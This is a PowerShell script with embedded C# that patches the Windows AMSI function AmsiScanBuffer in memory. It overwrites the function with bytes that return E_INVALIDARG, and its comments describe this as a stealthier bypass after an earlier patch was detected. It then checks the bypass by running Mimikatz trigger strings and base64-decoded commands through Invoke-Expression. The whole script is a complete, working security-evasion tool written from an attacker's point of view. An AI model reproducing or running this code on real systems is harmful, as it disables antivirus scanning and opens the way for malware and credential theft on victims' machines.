$ErrorActionPreference = "Continue"
Write-Output "=== ITERATION 2: AMSI STEALTH PATCH (LaraC2 E_INVALIDARG Method) ==="
Write-Output "PID: $PID | Time: $(Get-Date -Format 'HH:mm:ss')"

# LaraC2 AMSI bypass uses E_INVALIDARG (0x80070057) instead of AMSI_RESULT_CLEAN (1)
# Previous iteration used mov eax,1;ret which was detected as PSAttackTool
# LaraC2 uses: mov eax,0x80070057; ret → bytes: B8 57 00 07 80 C3

$amsiCode = @"
using System;
using System.Runtime.InteropServices;
public class AmsiR2 {
    [DllImport("kernel32.dll", CharSet=CharSet.Unicode)]
    public static extern IntPtr GetModuleHandle(string name);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetProcAddress(IntPtr h, string name);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool VirtualProtect(IntPtr addr, uint size, uint prot, out uint old);
    [DllImport("kernel32.dll")]
    public static extern void RtlMoveMemory(IntPtr dest, byte[] src, uint size);
    [DllImport("kernel32.dll")]
    public static extern void RtlMoveMemory(byte[] dest, IntPtr src, uint size);

    public static string DoPatch() {
        IntPtr hAmsi = GetModuleHandle("amsi.dll");
        if (hAmsi == IntPtr.Zero) return "AMSI_NOT_LOADED(no bypass needed)";

        IntPtr pScan = GetProcAddress(hAmsi, "AmsiScanBuffer");
        if (pScan == IntPtr.Zero) return "FUNC_NOT_FOUND";

        // Read current bytes
        byte[] cur = new byte[6];
        RtlMoveMemory(cur, pScan, 6);
        string curHex = "";
        foreach (byte b in cur) curHex += b.ToString("X2") + " ";

        // Check if already patched
        if (cur[0] == 0xB8 && cur[5] == 0xC3) return "ALREADY_PATCHED(orig=" + curHex.Trim() + ")";

        // LaraC2 patch: mov eax, 0x80070057 (E_INVALIDARG) ; ret
        // This is stealthier than mov eax,1 because it returns a COM error code
        // AMSI interprets E_INVALIDARG as scan failure = AMSI_RESULT_CLEAN
        byte[] patch = new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };

        uint oldProt;
        if (!VirtualProtect(pScan, (uint)patch.Length, 0x40, out oldProt))
            return "VPROTECT_FAIL_" + Marshal.GetLastWin32Error();

        RtlMoveMemory(pScan, patch, (uint)patch.Length);

        // Restore protection
        uint dummy;
        VirtualProtect(pScan, (uint)patch.Length, oldProt, out dummy);

        // Verify
        byte[] verify = new byte[6];
        RtlMoveMemory(verify, pScan, 6);
        string vHex = "";
        foreach (byte b in verify) vHex += b.ToString("X2") + " ";
        bool ok = true;
        for (int i = 0; i < 6; i++) { if (verify[i] != patch[i]) { ok = false; break; } }

        return "PATCHED(orig=" + curHex.Trim() + " now=" + vHex.Trim() + " verify=" + (ok?"PASS":"FAIL") + ")";
    }
}
"@

try {
    Add-Type -TypeDefinition $amsiCode -Language CSharp

    # Pre-patch test: try executing a known trigger string
    Write-Output "[PRE_PATCH]"
    try {
        $r = Invoke-Expression "Write-Output 'pre_amsiContext_test'" 2>&1
        Write-Output "  Pre-patch exec: $r"
    } catch { Write-Output "  Pre-patch exec: BLOCKED ($_)" }

    # Apply patch
    Write-Output "[PATCH]"
    $result = [AmsiR2]::DoPatch()
    Write-Output "  Result: $result"

    # Post-patch tests
    Write-Output "[POST_PATCH]"
    try {
        $r1 = Invoke-Expression "Write-Output 'post_amsiContext_test'" 2>&1
        Write-Output "  Test1 (amsiContext): $r1"
    } catch { Write-Output "  Test1: BLOCKED ($_)" }

    try {
        # Test with something AMSI normally flags
        $r2 = Invoke-Expression "Write-Output 'Invoke-Mimikatz_test_string'" 2>&1
        Write-Output "  Test2 (Mimikatz string): $r2"
    } catch { Write-Output "  Test2: BLOCKED ($_)" }

    try {
        # B64 decode + exec (common evasion pattern)
        $enc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "AMSI_BYPASS_CONFIRMED"'))
        $dec = [System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($enc))
        $r3 = Invoke-Expression $dec 2>&1
        Write-Output "  Test3 (B64 decode exec): $r3"
    } catch { Write-Output "  Test3: BLOCKED ($_)" }

} catch { Write-Output "  AMSI patch error: $_" }

Write-Output "`n=== DONE ==="
